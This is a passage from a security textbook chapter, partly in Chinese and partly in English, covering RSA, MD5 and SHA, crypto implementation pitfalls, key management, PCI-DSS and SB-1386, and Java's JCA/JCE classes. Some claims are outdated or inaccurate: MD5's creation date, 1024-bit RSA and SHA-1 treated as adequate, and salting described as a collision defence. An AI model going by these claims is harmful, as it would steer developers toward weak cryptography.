RSA 算法是世界上最流行的非对称加密算法。该算法由 MIT 的 Ron Rivest、Adi Shamir 和 Leonard Adleman 创建——因此缩写 RSA 取自他们的姓氏。RSA 是世界上第一个可同时用于数字签名和加密的算法。

RSA 使用其密钥生成方法，基于大质数的运算，创建一对公钥和私钥，称为密钥对。用公钥加密的数据只能使用其对应的私钥解密，反之亦然。我们在 8.1.3 节中已经强调，非对称加密除了满足保密性的基本前提外，还可用于身份验证和不可否认性。RSA 在软件实现中非常流行，并用于操作系统。RSA 还用于密钥交换，其中对称密钥使用接收者的公钥加密并发送给接收者，接收者只能使用相应的私钥解密对称密钥。

RSA 的推荐密钥长度为 1024 位及以上。512 位的密钥长度不被认为适用于当前的实现。Java 加密扩展提供了生成 RSA 密钥对并使用生成的密钥执行操作的功能。

##### 8.2.2.6 MD5

MD5 是世界上最流行的单向哈希函数之一。MD5 生成 128 位的哈希值。哈希函数在明文消息或文件经过加密算法处理后生成固定长度的哈希值。MD5 算法已被广泛用于涉及单向哈希函数的多种实现，包括 SSL 证书和数字签名，并且也广泛用于在上传和下载过程中计算文件的校验和。MD5 由 Ron Rivest 于 1996 年创建。它旨在取代当时使用的前一代哈希函数 MD4。它已被行业广泛采用。它在 SSL 证书、数字签名和 IPsec 实现中被广泛使用，甚至被美国内华达州博彩管理局用于确保老虎机 ROM 未被篡改。然而，MD5 算法中发现了缺陷，并于 2004 年曝光，当时证明 MD5 哈希值并非没有碰撞（即，大量不同的明文消息经哈希后可能产生相同的哈希值）。2007 年，研究人员证明，MD5 SSL 证书可以被复制并用于恶意目的，例如利用基于 MD5 的复制 SSL 证书因碰撞漏洞而将用户重定向到恶意网站。US-CERT（计算机应急响应小组）现已将 MD5 声明为不安全的哈希算法，并建议使用 SHA-1 或更好的算法来对敏感数据进行哈希处理。




##### 8.2.2.7 SHA

安全哈希算法（SHA）是由 NSA 设计的一组哈希函数。共有三种 SHA 算法，分别称为 SHA-0、SHA-1 和 SHA-2。SHA-1 是 SHA 算法中最流行的哈希函数，也是商业产品中采用最广泛的。SHA-1 中发现了一些弱点，这促使开发出了更强大的 SHA-2，SHA-3 也在开发中，并将基于 2008 年至 2012 年之间的某次竞赛来选定。

SHA-0 于 1993 年由 NIST 作为规范发布。1995 年，SHA-1 取代了它，修正了 SHA-0 的一些缺陷。SHA-1 和 SHA-0 从可变长度的消息或文件生成 160 位哈希值（消息摘要）。

SHA-2 是为了克服 SHA-1 的弱点而创建的。它由 SHA-224、SHA-256、SHA-384 和 SHA-512 算法组成，消息摘要的长度体现在 SHA 后面的数字中。由于该算法存在已知缺陷，NSA 建议停止使用 SHA-1。NSA 规定到 2010 年，所有政府信息必须迁移到 SHA-2。

#### 8.2.3 Web 应用程序中加密的实施影响

在当前的 Web 应用程序开发世界中，存在多种密码学实现。组织和开发者已经意识到，密码学是保护数据最有效的手段之一，并已采取某些措施来实现这一目标。然而，在 Web 应用程序中实施密码学时存在多种问题，主要是由于缺乏意识，在某些情况下，还存在疏忽以及开发 Web 应用程序的组织缺乏强大的安全文化。我们将深入探讨 Web 应用程序中密码学不当实施的一些示例，并突出其失败原因以及这些实施的补救措施。它们如下：

- 自研加密
- 弱密码
- 不安全的实现——强密码
- 弱或不存在的传输层安全

##### 8.2.3.1 自研加密

这是 Web 应用程序中密码学实施不安全的主要原因之一。几个 Web 应用程序开发者认为自己能够开发出能够保护敏感信息的“算法”，且性能开销最小——例如，使用信用卡号每位数字的减法和乘法方案来生成密文，并执行相同的基本算术运算的逆运算。此类尝试不仅因其极度简单而可笑，还会让组织产生虚假的安全感，认为其敏感信息无法被访问，而情况往往恰恰相反。像 AES 和 Triple DES 这样的行业标准加密算法之所以成为行业标准，是有原因的。它们经过了业内最先进的密码分析人员和知识渊博的行业成员的广泛测试，只有在经过多年测试后，才被命名为适合用于保护敏感和机密信息的算法。

几个应用程序供应商还声称，其应用程序采用了一种“专有加密方法”，该方法过于机密而无法披露，并坚称其能够抵御任何攻击。如果组织和个人认真保护其敏感信息，建议远离此类声明，因为正如我们已经看到的，当加密算法的机制向公众公开时，其效果最好。加密算法中唯一的秘密元素是密钥。这些专有加密算法通常由受保护数据的简单替换和转置组成，未经任何组织（无论是政府还是其他组织）测试和验证。

##### 8.2.3.2 弱密码

在本章中，我们讨论过加密密钥和哈希函数被破解的问题。一旦算法被某些密码攻击（尤其是暴力攻击）破解，就被视为已破解；因此，在商业环境中用于保护敏感信息是不安全的。然而，在多种情况下，Web 应用程序开发者仍在使用弱密码，并未意识到继续使用加密算法或哈希函数的潜在危险。最重要的例子是 MD5，它仍然是一种非常流行的哈希函数，用于保护用户密码，也广泛用于 SSL 证书以提供消息完整性。MD5 已被证明不安全，并已通过针对它的碰撞攻击被破解。另一个弱算法的经典例子是使用 RC4，RC4 的一种变体仍在用于通过 WEP 保护无线网络。WEP 已被标记为不安全的无线网络实现，用户被鼓励迁移到 WPA。Web 应用程序开发者应当认识到，DES、MD5、RC4 和 SHA-1 等弱算法不应用于处理和存储敏感信息的关键任务 Web 应用程序中。

##### 8.2.3.3 强密码的不安全实现

使用强密码加密数据通常是保护敏感信息的密码学实施中较容易的部分。更困难的部分是在密钥和加密数据存储在文件或数据库中后，保持其机密性。密钥管理是密码学中最重要但常被忽视的方面之一，组织若忽视此点将自食其果。密钥管理包括密钥的安全生成、存储、传输、吊销和更换。密钥是任何加密系统中最机密的方面，而基于容易猜测的密码或密码短语的弱密钥常被用作保护数据的密钥。密钥以未加密的网络流量形式传输，这为攻击者嗅探流量并利用密钥提供了机会。密钥还以最不当的位置和不安全的方式存储，确保即使使用最强大的加密算法加密的数据，由于密钥管理无效，其提供的任何机密性都将变得无用。

##### 8.2.3.4 弱或不存在的传输层安全

有意保护静态数据的组织不能忽视传输层安全。传输层安全是加密传输中数据的过程。Web 应用程序密码学的最佳实践之一是将加密密钥存储在与 Web/应用程序服务器分离的系统中。这导致应用程序通过网络访问加密密钥。加密密钥通过网络传输，以便应用程序访问这些密钥来加密和解密数据。如果用于传输密钥的网络链路未加密，捕获网络流量的攻击者将能够访问加密密钥，这可能导致加密敏感信息的未授权披露。这使得敏感数据的加密变得无效。这类似于用复杂的钥匙锁上高安全保险箱的钥匙，然后将同一把钥匙留在地垫下。密钥需要通过加密链路传输或交换，这要求不仅为用户访问 Web 应用程序实施传输层安全，还要为密钥和其他关键信息的交换实施传输层安全。

#### 8.2.4 密钥管理——原则与实际实施

数据加密是数据保护挑战的一部分。世界上大多数安全专家都同意，这是使用加密保护数据所完成的更大数据保护拼图中的一小部分；需要解决的更大拼图是密钥管理问题。密钥管理是整个数据保护领域中最关键的方面之一。用于保护存储数据的密钥也必须受到某些安全控制，这一点至关重要。密钥管理涵盖与保护应用程序中敏感数据所使用的加密密钥相关的多项安全实践活动：

- 密钥使用的一般准则
- 密钥生成
- 密钥存储
- 密钥传输
- 密钥使用期限
- 密钥吊销

##### 8.2.4.1 密钥使用的一般准则

以下是加密密钥使用的一些一般准则：

- 单个密钥应仅用于一个目的。同一密钥不应用于多个目的和任务。将同一密钥用于多个目的将降低该密钥所用于的每个目的所提供的安全性。
- 如果用于单一目的的密钥被泄露，那么造成的损害也会受到限制。例如，如果用于加密存储的敏感信息的密钥也用于加密传输过程中的信息，那么如果密钥被泄露，损害可能会更大。
- 应有一个密钥用于加密数据，另一个密钥用于加密用于加密数据的密钥。用于加密数据的密钥是 DEK，即 *数据加密密钥*，用于加密密钥的密钥称为 *KEK*，即 *密钥加密密钥*。
- DEK 和 KEK 需要存储在两个不同的位置，以确保获得数据库访问权限的攻击者也无法访问保护敏感数据的密钥。通常建议将 DEK（用于保护数据库中的信息）存储在单独的系统中，而将 KEK 存储在数据库中。这样，即使攻击者获得了密钥加密密钥，他或她也无法访问 DEK，因此也无法访问 DEK 保护的数据的明文。必须注意的是



存在多种实现类型，涉及各种类型的密钥，包括用于身份验证的密钥和用于生成随机数的密钥，但我们的实现中不会包含这些。

##### 8.2.4.2 密钥生成

以下准则应用于为 Web 应用程序加密敏感信息而生成强密钥：

- 建议 DEK 和 KEK 从符合 FIPS 标准的应用程序或硬件生成，或者至少从提供加密安全随机数的随机数生成器生成。不建议将用户定义的密钥用作加密用途的 DEK 或 KEK，因为它们通常包含字典单词或其他容易猜测的单词，这些单词可以通过推断或暴力破解来破解。如果加密密钥由用户密码创建，则需要实施一套严格的密码策略，以管理密码长度、复杂度和过期时间。

- 使用分组密码时，始终建议使用 CBC/CFB/OFB/CTR 模式进行分组密码加密，而不是 ECB，因为 ECB 提供的随机性较低，攻击者通过观察相似数据中形成的模式可能轻易推断出内容。

- 建议使用初始化向量执行加密和解密过程，以增加加密过程的随机性。初始化向量可以与敏感数据一起存储，因为它不需要保密。必须注意的是，只有密钥需要保持为秘密。

##### 8.2.4.3 密钥存储

应实施以下做法以确保密钥安全存储：

- 数据加密密钥（DEK）和密钥加密密钥（KEK）需要存储在远离应用程序的不同系统中。DEK 不应与其用于加密的数据存储在同一位置。

- 密钥理想情况下应由拥有密钥分割知识¹的密钥保管员维护。密钥保管员是组织中被指派确保加密密钥保密性的个人。

- 存储 DEK 和 KEK 的系统应受到包括强访问控制（仅特定个人可以访问系统）、文件完整性监控（确保密钥完整性未被篡改）和日志机制（确保对上述系统的任何访问均被记录，且个人在系统上的操作也会被记录在日志中）的充分机制保护。

##### 8.2.4.4 密钥使用期

加密密钥可使用的时期称为*密码周期*。在选择密码周期时，需要考虑多个因素。一些因素包括算法强度、密钥用途、正在加密的信息量等。众所周知，较短的密码周期更适合更高级别的安全性；然而，这并非总是可行，因为加密密钥可能已被用于加密分布在多个大洲的数据库和服务器中的大量数据，使得用一个密钥完全解密数据并用另一个密钥重新加密整个数据集变得极其麻烦。NIST 建议 DEK 在被另一个密钥替换前可使用 2 至 3 年，以确保安全性。在使用期间，必须安全存储它们。但是，某些合规要求（如 PCI-DSS 和 PA-DSS）要求每年更换加密密钥，这将要求组织每年更换加密密钥。

KEK 的密码周期不应超过 DEK 的密码周期。事实上，如果 KEK 比 DEK 更频繁更换将是理想的，因为 KEK 加密的信息量不如 DEK 大，但 KEK 作为*密钥之密钥*，未经授权的密钥泄露风险更大。

##### 8.2.4.5 密钥吊销

应实施以下准则以吊销加密密钥并用新加密密钥替换：

- 当已知密钥已被泄露或怀疑加密密钥被泄露时，必须吊销它们并用另一组密钥替换。

- 当发生泄露或怀疑泄露时，组织必须参考书面密钥管理手册，以确保能够平稳且有条理地处理吊销和重新生成密钥的过程。

- 当密钥被泄露或怀疑被泄露时，密钥保护的所有数据都被视为已暴露。组织必须确保所有受保护的数据使用旧密钥解密，并使用新密钥重新加密。

- 必须注意的是，当数据使用旧密钥解密并用新密钥重新加密替换时，数据仍然处于*暴露*状态，因为旧密钥已被泄露，泄露密钥的个人将想要访问数据并解密它。因此，组织应确保重新生成密钥的过程（即用新密钥提供的加密替换旧密钥）在严格监督下进行，确保未经授权的个人无法访问数据。

- 用于替换旧密钥的新密钥应与先前使用的密钥一样强，甚至更强。

- 先前使用的初始化向量（在使用旧密钥加密和解密数据的过程中）也必须随新加密密钥的引入而替换。

- 旧密钥需要安全销毁。例如，所有携带密钥副本的介质都必须经过安全擦除（即密钥被多次覆盖）到一组随机比特。

#### 8.2.5 安全合规与密码学

合规要求是实施强密码学和数据保护技术的主要影响因素之一。某些合规标准不是规定性的，也没有专门要求对敏感数据进行加密。这些合规标准通常要求安全控制源自风险评估，如果将加密实施确定为敏感信息的控制措施之一，则密码学也将包含在安全计划中。

某些标准将密码学规定为数据保护措施之一，某些标准则对存储或传输未加密敏感信息的组织施加某些处罚。让我们探讨一些关于加密和密钥管理的具体合规要求：

- PCI 标准

- SB 1386

##### 8.2.5.1 PCI 标准

让我们简要回顾一下 PCI 标准的相关知识。PCI-DSS 是当今最重要的安全合规标准之一。任何存储、处理或传输持卡人信息的组织都必须遵守此标准。这包括商家和服务提供商，例如信用卡处理公司，以及与其共享持卡人信息的合作伙伴。PCI 标准是一套 12 项要求，涵盖信息安全的所有领域，包括物理安全、网络安全、主机安全和应用安全。标准的要求 3 涉及存储持卡人数据的保护，标准的要求 4 涉及传输过程中持卡人信息的保护。让我们探讨该标准在数据安全和密码学方面的一些具体要求：

- 要求 3.4 规定，PAN（16 位卡号）需要通过强加密例程、使用强单向哈希函数、截断或索引令牌/填充等方式变得不可读。PCI-DSS 仅允许实体存储 PAN、持卡人姓名和过期日期。
  - 加密是保护存储持卡人信息的最流行方法之一。加密持卡人信息时，必须牢记应使用强加密算法。NIST SP 800-57（加密密钥管理建议）的表 4 提供了一系列安全的加密算法。任何被认为在 2030 年或之后仍安全的加密算法，均被认为适用于保护持卡人信息。三重 DES（112 位）和 AES（128、192 和 256 位）是 NIST SP 800-57 表 4 中提及的、在 2030 年之后仍被认为安全的算法。

- 要求 3.4.1 要求，如果数据使用全盘加密存储，则除操作系统访问控制外，还需实施单独的逻辑访问控制。
  - 全盘加密是一种常见的密码学实现，其中存储某些敏感信息的整个磁盘被加密。在某些情况下，访问硬盘上加密信息的逻辑访问控制与该机器上操作系统的逻辑访问控制相同。此做法被禁止



受PCI-DSS约束，因为这可能导致外部攻击者、系统用户或管理员可能因单一逻辑访问控制机制而危及持卡人数据。

- Requirement 3.5 of the PCI-DSS mostly discusses encryption key management, where some of the requirements relate to the strength of the keys generated, the security over the distribution process of the key, secure storage of the key, key changes, split control over keys, and retirement/revocation of keys.
  - PCI-DSS requires key management to be in place for encrypted cardholder data. Key management includes all the topics that were discussed in the previous section. In the case of Web applications, it is recommended that the application should drive the encryption process and the process of key management.
- Requirement 4.1 of the PCI-DSS mandates the use of SSL/TLS or IPSec for the purposes of transmitting cardholder data over open, public networks.
- In the case of Web applications, implementing strong SSL/TLS protection is one of the common best practices to ensure that the data being transmitted is protected and is not vulnerable to sniffing and network monitoring attacks. We have already discussed the implementation for secure transmission of sensitive information in detail in section 8.4.

##### 8.2.5.2 SB-1386

SB 1386 is popularly known as the California Breach Security Information Act. The state of California has created this legal requirement where organizations are mandated to disclose information about any security breaches involving unauthorized disclosure of stored personal information of California residents. The law motivates an organization to adopt a strong posture on information security considering the reputational and financial backlash it would face after a mandatory disclosure of a security breach. Personal information, according to the standard, can be defined as the individual's first name or first initial and last name, in combination with one or more of the following: Social Security number, California state identification number, account number, or credit/debit card information, passwords, PINs, or access codes.

The SB1386 mandates that a breach involving unencrypted personal records of California state citizens has to mandatorily disclose the said breach. This essentially means that if all personal information stored is encrypted, then the organization would be outside the purview of the requirements of the SB-1386.

### 8.3 Web 应用程序加密的 Java 实现

Recall that we discussed the security architecture overview of the new Java platform in Chapter 7 and briefly highlighted the importance of the Java security modules, namely Java Cryptography Architecture (JCA), Java Secure Socket Extensions (JSSE), Java Logging APIs, Java Authentication & Authorization Services (JAAS), and Secure Java Coding practices. In this chapter, we will elaborate on the cryptography architecture of the Java Platform and its importance in protecting the data at rest and data in transit.

The JCA has been based on following solid design principles—implementation independence, Implementation interoperability, algorithm extensibility, and independence.

#### 8.3.1 实现独立性

The applications engaged in encryption activities need not implement security algorithms. Instead, they can request these algorithms as “security services” from the underlying Java platform. Under such circumstances, security services are implemented by security service providers and are plugged into the Java platform via a standard interface. An application requiring such security services may, therefore, rely on multiple independent providers for security functionality.

Implementation independence in JCA is achieved using a cryptographic service provider (CSP) or provider-based architecture. The term provider refers to a package or set of packages that implement one or more cryptographic services, such as digital signature algorithms, message digest algorithms, and key conversion services. The principle of implementation interoperability is of significance in the design of JCA.

#### 8.3.2 实现互操作性

The security service providers are interoperable across applications. This essentially means that an application is not bound to any specific security service provider, and a security service provider is also not bound to a specific application.

Implementation interoperability essentially means that various implementations can work with each other. For example, a key from one provider can be used by another provider, or a signature from one provider can be easily verified by other provider. This would mean that for the same algorithm, a key generated by one provider would be usable by another, or a signature generated by one provider would be verifiable by another.

#### 8.3.3 算法可扩展性和独立性

The Java platform from Sun Microsystems and its licensees includes a number of built-in providers that implement a set of security services that can be easily used in building secure applications. The new Java platform also supports the installation of custom security service providers that implement security services other than the existing services. Also, while it is very difficult to achieve a complete algorithm independence, a JCA allows achieving a partial algorithm independence by defining types of cryptographic “engines” (or services) and defining classes that provide the functionality of these cryptographic engines.

Therefore, all the necessary cryptographic requirements, such as digital signatures and message digests, can be used as services without worrying about the implementation details. Even cryptographic algorithms can be used as service, without having to look into the details relating to their implementation.

Before we delve into the details of JCA, it is important to discuss Java Cryptographic Extensions (JCE). The JCE is essentially a framework under the JCA and extends the JCA by simply exposing more engines and including an additional provider, the SUNJCE provider, that includes one or more implementations for each engine.

The JCE framework places its classes in a different package, javax.crypto. Some of the JCE specific aspects are Cipher Class (for performing encryption and decryption operations), KeyGenerator (for producing secret keys used by ciphers), SecretKeyFactory (that operate exclusively on SecretKey instances), KeyAgreement, and MAC.

The JCA and the JCE thus represent a complete cryptographic platform for the Java environment. Developers interested in infusing cryptographic security aspects need to carefully imbibe

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_210_0.png)

Figure 8.10 Provider architecture for the JCA.

the key aspects of both JCE and JCA to arrive at the appropriate functionality of the security of the application in question.

#### 8.3.4 架构细节

Recall that we indicated earlier that JCA is a provider-based architecture and, based on this architecture, implementation independence can be achieved using the cryptography service provider (CSP)-based model. Let's dive a bit deeper into the CSP and examine the architectural details. Figure 8.10 illustrates the provider architecture for the JCA.

##### 8.3.4.1 加密服务提供者（CSP）

CSPs provide a package (or a set of packages) that are concrete implementations of advertised cryptographic algorithms. The Java development IDE/SDK from the product vendors usually is packed with one or more CSPs installed and configured by default. JCA offers a set of APIs that allow Java developers to query to determine the providers and the cryptographic services information. Java also makes it easy for application developers to add additional providers. Many third-party provider implementations are already available that can be suitably used in developing a strong cryptographic implementation for Web applications. Based on this, the developers of secure Web applications may appropriately configure their runtime environment to specify the provider preference order.

The preference order is the order in which providers are searched for requested services when no specific provider is requested. This kind of architecture renders the demand of a secure application simple and convenient. An application developer may easily request a particular type of object (for example, a MessageDigest) and a particular algorithm or service (for example, MD5 algorithm). In return, the developer has an access to the implementation from one of the installed providers. Alternatively, the developer can also request the objects from any other CSP. Most often, the provider uses an appropriate name. For example,

```
md = MessageDigest.getInstance ("MD5"); or
md = MessageDigest.getInstance ("MD5", "We45MD5S");
```



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_211_0.png)

图 8.11 来自提供者 We45 的 MD5 哈希算法功能请求。

让我们了解在实际 Java 实现场景中它是如何工作的。在图 8.11 中，开发人员通过 Web 应用程序请求 MD5 消息摘要实现。假设在此示例中，应用程序开发人员可以访问多个消息摘要算法（MD5、SHA-1、SHA-256 和 SHA-512），并且提供者按偏好顺序排列，从左到右（1–3）。在这种情况下，当应用程序请求 MD5 算法实现而不指定提供者名称时，CSPs 将按偏好顺序搜索，并返回第一个提供该特定算法的提供者的实现——在此示例中为 We45MD5。

在图 8.12 中，开发人员通过 Web 应用程序请求来自特定提供者 We45MD5 的 MD5 算法实现。这次返回了 We45MD5 的实现，即使一个偏好顺序更高的提供者 ProviderB 也提供了等效的 MD5 实现。

#### 8.3.5 JCA 的核心类、接口和算法

JCA 中的核心类、接口和算法可分类如下：

- Provider 和 Security 类
- 引擎类和算法
- 密钥接口和类
- 用于算法参数规范和密钥规范的类和接口
- 杂项和实用程序类

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_212_0.png)

图 8.12 来自提供者 WE45 的 MD5 哈希算法功能请求。

##### 8.3.5.1 Provider 和 Security 类

java.security.Provider 是所有安全提供者的基类。每个 CSP 包含此类的一个实例，该实例包含提供者的名称并列出其实现的所有安全服务/算法。JCA 的 Provider 类的设计方式使得基于此类的提供者包可以实现多种类型的服务。此类代表 Java Security API 的一个“提供者”，其中提供者实现 Java Security 的部分或全部内容。提供者可能实现的服务子集包括以下内容：

- 算法（例如 DSA、MD5、RSA 或 SHA-1）
- 密钥生成、转换和管理功能

每个提供者在其实现中提供名称和版本号，并配置为在其安装的每个运行时中提供服务。当需要特定算法的实例时，JCA 框架会查询提供者的数据库，如果找到合适的匹配项，则创建该实例。表 8.1 概述了 Provider 类及其功能。

Security 类管理已安装的提供者和安全范围属性。它仅包含静态方法，且从不实例化。添加或删除提供者以及设置安全属性的方法只能由受信任的程序执行。表 8.2 概述了 Security 类。

##### 8.3.5.2 引擎类和算法

JCA（或 JCE）中的引擎类旨在提供特定类型加密服务的接口，该服务独立于特定的加密算法或提供者。引擎提供以下内容之一：

- 加密操作（例如，加密、数字签名、消息摘要）
- 加密材料的生成器或转换器（例如，密钥和算法参数）
- 封装加密数据并可在更高抽象层中使用的对象（密钥库或证书）

引擎类如下：

- SecureRandom
- MessageDigest
- Signature
- Cipher

| Method | Description and Remarks |
|---|---|
| elements() | 此方法返回此哈希表中值的枚举。 |
| entrySet() | 此方法返回此提供者中包含的属性条目的不可修改的集合视图。 |
| get(Object key) | 此方法返回指定键映射到的值，如果此映射不包含该键的映射，则返回 null。 |
| getInfo() | 此方法以人类可读的格式返回提供者及其服务的描述。 |
| getName() | 此方法返回给定提供者的名称。 |
| getProperty(String key) | 此方法在此属性列表中搜索具有指定键的属性。 |
| getService(String type, String algorithm) | 此方法返回描述此提供者对指定类型的算法或别名的实现的服务。 |
| getServices() | 获取此提供者支持的所有服务的不可修改集合。 |
| getVersion() | 返回此提供者的版本号。 |
| keys() | 返回此哈希表中键的枚举。 |
| keySet() | 返回此提供者中包含的属性键的不可修改的集合视图。 |
| load(InputStream inStream) | 从输入流读取属性列表（键和元素对）。 |
| put(Object key, Object value) | 将键属性设置为指定的值。 |
| putAll(Map<?, ?> t) | 将指定映射中的所有映射复制到此提供者。 |
| putService(Provider.Service s) | 添加服务。 |
| remove(Object key) | 删除键属性（及其对应的值）。 |
| removeService(Provider.Service s) | 删除先前使用 putService() 添加的服务。 |
| values() | 返回此提供者中包含的属性值的不可修改的集合视图。 |

| Method | Description |
| :--- | :--- |
| addProvider(Provider provider) | 此方法将提供者添加到下一个可用位置。 |
| getAlgorithmProperty(String algName, String propName) | 此方法用于返回属性的值（现已弃用。建议改用新的基于提供者且与算法无关的 AlgorithmParameters 和 KeyFactory 引擎类。） |
| getAlgorithms(String serviceName) | 此方法返回一组字符串，包含指定 Java 加密服务（例如 Signature、MessageDigest、Cipher、Mac、KeyStore）的所有可用算法或类型的名称。 |
| getProperty(String key) | 此方法返回给定键的属性值。 |
| getProvider(String name) | 此方法返回安装了指定名称的提供者（如果有）。 |
| getProviders() | 此方法返回包含所有已安装提供者的数组。 |
| getProviders(String filter) | 此方法返回包含满足指定选择条件的所有已安装提供者的数组，如果未安装此类提供者，则返回 null 对象。 |
| insertProviderAt(Provider provider, int position) | 此方法尝试在指定位置添加新提供者。 |
| removeProvider(String name) | 此方法尝试删除指定名称的提供者。 |
| setProperty(String key, String datum) | 此方法尝试设置安全属性值。 |

- 消息身份验证码 (MAC)
- KeyFactory/SecretKeyFactory
- KeyPairGenerator
- KeyGenerator
- KeyAgreement
- AlgorithmParameters
- AlgorithmParameterGenerator
- KeyStore
- CertificateFactory
- CertPathBuilder
- CertPathValidator
- CertStore

我们将在以下部分中选择一些重要的引擎类/算法。

###### 8.3.5.2.1 SecureRandom 类

在许多情况下，开发人员需要为对称算法生成密钥和初始化向量。在这种情况下，SecureRandom 类将有助于生成真随机数，如上所述。SecureRandom 类提供两个重要方法来实现这一点——getProvider() 和 getAlgorithm()。有关 SecureRandom 类的更多详细信息如下：

SecureRandom 扩展 Random 类，并提供“加密安全”的随机数生成器 (RNG)。加密安全的随机数基本上意味着它最低限度符合联邦信息处理标准 (FIPS) 140-2《加密模块安全要求》第 4.9.1 节中指定的统计随机数生成器测试。此外，重要的是该类应生成非确定性 RNG 输出。因此，传递给 SecureRandom 对象以生成 RNG 的任何种子材料都必须是不可预测的，并且所有 SecureRandom 输出序列都必须是加密安全的。SecureRandom 实现可以生成伪随机数（使用确定性算法从真随机种子生成伪随机序列）和真随机数（其他生成真随机数的实现）。此类还可用于生成存储在用户会话中的随机请求令牌，以防止跨站点请求伪造 (CSRF)。CSRF 防护已在第 7 章中讨论。

###### 8.3.5.2.2 MessageDigest 类

java.security 包中的 MessageDigest 类本质上是扩展 MessageDigestSpi 类的抽象类。此 MessageDigest 类为应用程序提供消息摘要算法服务，例如 MD5 或 SHA。消息摘要是安全的单向哈希函数，可将任意可变长度的明文转换为固定长度的哈希值。

MessageDigest 的过程如下：MessageDigest 对象开始时处于初始化状态。数据通过使用 update()、reset() 和 digest() 等方法进行处理。信息使用一个或多个重载的 update() 方法进行处理。可以随时调用 reset() 等方法来重置摘要。一旦所有数据/信息都已更新，应调用其中一个 digest() 方法来完成



哈希计算。**digest()** 方法对于给定的更新次数只能调用一次。在调用 **digest()** 方法后，**MessageDigest** 对象将重置为其初始化状态。

为防止生日攻击（第 8.1.6 节）或碰撞，建议在哈希处理中使用盐值。盐值是添加到哈希过程中的随机字节值，用于为哈希值引入更多随机性，确保其具有抗碰撞性。盐值理想情况下应为 64 位值（PKCS5 标准推荐）。可以通过 **update()** 方法将盐值引入哈希过程。盐值可以以明文形式与哈希信息一起存储。每个条目的盐值应当不同。

###### 8.3.5.2.3 Cipher 类

Cipher 类提供用于信息加密和解密操作的加密密码功能。需要注意的是，这是一个非常重要的类，构成了 JCE 框架的核心。要实例化一个密码对象，应用程序开发者调用密码的一个重载 **getInstance()** 方法，并将请求的“转换”名称传递给它。

如上所述，转换本质上是一个字符串对象，用于描述对给定输入执行以产生某些输出的操作（或一组操作）。转换始终包括加密算法的名称（例如 DES），后面可能跟随反馈模式和填充方案。

Cipher 类拥有多种实用方法，用于执行各种加密/解密操作。其中一些方法为 **init()**、**update()** 和 **doFinal()**。

###### 8.3.5.2.4 KeyFactory 类

**KeyFactory** 类有助于构建密钥工厂。借助 **KeyFactory**，开发者可以生成公钥、私钥，甚至转换。**KeyFactory** 的这一特性在密钥转换中非常有用。工厂有助于将密钥（不透明加密密钥，类型为 key）转换为密钥规范（底层密钥材料的透明表示），反之亦然。这样一来，密钥工厂在性质和功能上都是双向的。

在企业环境中，同一个密钥可能存在多个兼容的密钥规范。例如，DSA 公钥可以使用诸如 DSAPublicKeySpec 或 X509EncodedKeySpec 之类的密钥规范来指定。在这种情况下，可以使用密钥工厂在兼容的密钥规范之间进行转换。

###### 8.3.5.2.5 KeyGenerator 类

JCE 的此类提供对称密钥生成器的功能。开发者可以使用合适的 **getInstance()** 方法来构建此类的 **KeyGenerator** 对象。**KeyGenerator** 对象本质上是可重用的，同一个 **KeyGenerator** 对象可以重复用于生成更多密钥。JCE 提供两种生成密钥的方式：通过对 **KeyGenerator** 对象进行算法特定初始化，或进行算法独立初始化。

作为算法特定初始化的一部分，JCE 提供两个带有 AlgorithmParameterSpec 参数的 init 方法：**init(AlgorithmParameterSpec params)** 和 **init(AlgorithmParameterSpec params, SecureRandom random)**。请注意，后者 init() 方法使用用户指定的随机源。同样，对于算法独立初始化，JCE 提供三种不同类型的 init() 方法，它们共享 keysize 和随机源的概念。此 KeyGenerator 类的一个 init 方法版本将 keysize 和随机源作为参数类型。另一种 init 方法变体仅接受一个 keysize 参数，第三种 init 方法变体仅使用最高优先级已安装提供程序的 SecureRandom 实现作为随机源。由于在调用这些算法独立 init 方法时未指定其他参数，因此由提供程序决定要与每个密钥关联的算法特定参数（如果有）的选择。

##### 8.3.5.3 密钥接口和类

java.security.Key 接口是所有“不透明”密钥的顶级接口。此接口允许定义所有不透明密钥对象共享的功能。不透明密钥表示意味着无法直接访问构成密钥的“密钥材料”。这样一来，“不透明”密钥提供由密钥接口定义的三个方法——getAlgorithm()、getFormat() 和 getEncoded()——来访问密钥材料。所有不透明密钥都具有三个特性——算法、编码形式和格式。我们将简要探讨这些特性：

- **算法**—算法是指特定密钥的加密算法。密钥算法通常是对称算法（AES、3DES、DES）或非对称操作算法（例如 DSA 或 RSA），这些算法将与那些算法以及相关算法（例如 MD5withRSA 或 SHA1withRSA）一起工作。
- **编码形式**—当需要在 Java 虚拟机之外使用密钥的标准表示（例如在传输密钥时）时，使用密钥的外部编码形式。密钥根据标准格式（例如 X.509 或 PKCS#8）进行编码，并使用 getEncoded() 方法返回。
- **格式**—编码密钥的格式名称。它由 getFormat() 方法返回。密钥通常通过 KeyGenerator 和 KeyPairGenerator 等密钥生成器、证书、密钥规范（使用 KeyFactory）或访问用于管理密钥的密钥库数据库的 KeyStore 实现来获取。可以使用 KeyFactory 按算法相关方式解析编码密钥。也可以使用 CertificateFactory 解析证书。

另一方面，在透明密钥表示中，可以通过相应密钥规范类中定义的某个 get() 方法单独访问每个密钥材料值。例如，DSAPrivateKeySpec 类实现了 KeySpec 接口，用于指定带有其关联参数的 DSA 私钥。DSAPrivateKeySpec 具有以下方法——getX()、getP()、getQ() 和 getG()。getX() 方法返回私钥 x，用于检索用于计算的 DSA 算法参数。我们使用 getP() 获取素数 p，使用 getQ() 方法获取子素数 q，并使用 getG() 方法获取基数 g。同样，RSAPrivateCrtKeySpec 类扩展了 RSAPrivateKeySpec 类，具有以下方法：getPublicExponent()、getPrimeP()、getPrimeQ()、getPrimeExponentP()、getPrimeExponentQ() 和 getCRTCoefficient()。这些方法返回公共指数 e 及相关的中国剩余定理（CRT）信息值——模数 n 的素因子 p、n 的素因子 q、指数 d mod (p – 1)、指数 d mod (q – 1) 以及系数（q 的逆）mod p。

### 8.4 传输中数据的保护

